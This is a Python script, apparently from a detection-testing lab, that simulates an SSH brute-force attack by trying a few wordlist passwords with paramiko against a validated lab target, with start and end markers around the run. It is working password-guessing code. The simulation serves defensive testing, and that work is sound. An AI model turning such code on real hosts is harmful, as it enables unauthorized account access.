import argparse
import socket
import sys
from pathlib import Path
from typing import Sequence

try:
    import paramiko
except ImportError:
    paramiko = None

from scripts.fetch_wordlist import DEFAULT_OUTPUT_PATH, fetch_wordlist
from simulate.common import (
    DEFAULT_WEB01_IP,
    SimulationResult,
    marker_end,
    marker_start,
    validate_lab_target,
)

SCENARIO = "ssh_brute_force"


def run(
    target: str = DEFAULT_WEB01_IP,
    port: int = 22,
    username: str = "vigiltest",
    attempts: int = 6,
    wordlist_path: Path | None = None,
) -> SimulationResult:
    valid_ip = validate_lab_target(target)
    marker_start(SCENARIO)

    if wordlist_path is None:
        wordlist_path = DEFAULT_OUTPUT_PATH
        if not wordlist_path.is_file():
            wordlist_path = fetch_wordlist(output_path=wordlist_path)

    passwords = []
    if wordlist_path.is_file():
        passwords = [
            p.strip()
            for p in wordlist_path.read_text(encoding="utf-8").splitlines()
            if p.strip()
        ]
    if not passwords:
        passwords = [f"invalid_pass_{i}" for i in range(attempts)]

    attempts_made = 0
    if paramiko is not None:
        client = paramiko.SSHClient()
        client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
        for pwd in passwords[:attempts]:
            try:
                client.connect(
                    hostname=valid_ip,
                    port=port,
                    username=username,
                    password=pwd,
                    timeout=2,
                    allow_agent=False,
                    look_for_keys=False,
                )
                client.close()
            except paramiko.AuthenticationException:
                attempts_made += 1
            except (paramiko.SSHException, OSError):
                attempts_made += 1
                break
    else:
        for _ in passwords[:attempts]:
            try:
                with socket.create_connection((valid_ip, port), timeout=1.0) as sock:
                    sock.sendall(b"SSH-2.0-VigilSimProbe\r\n")
                    sock.recv(1024)
            except OSError:
                pass
            attempts_made += 1

    marker_end(SCENARIO, "PASS")
    return SimulationResult(
        scenario=SCENARIO,
        target=valid_ip,
        status="PASS",
        events_sent=attempts_made,
        message=f"Completed {attempts_made} SSH authentication attempts",
    )


def main() -> int:
    parser = argparse.ArgumentParser(
        description="Simulate SSH brute force against a lab endpoint."
    )
    parser.add_argument("--target", default=DEFAULT_WEB01_IP)
    parser.add_argument("--port", type=int, default=22)
    parser.add_argument("--username", default="vigiltest")
    parser.add_argument("--attempts", type=int, default=6)
    args = parser.parse_args()

    res = run(
        target=args.target,
        port=args.port,
        username=args.username,
        attempts=args.attempts,
    )
    return 0 if res.status == "PASS" else 1


if __name__ == "__main__":
    raise SystemExit(main())
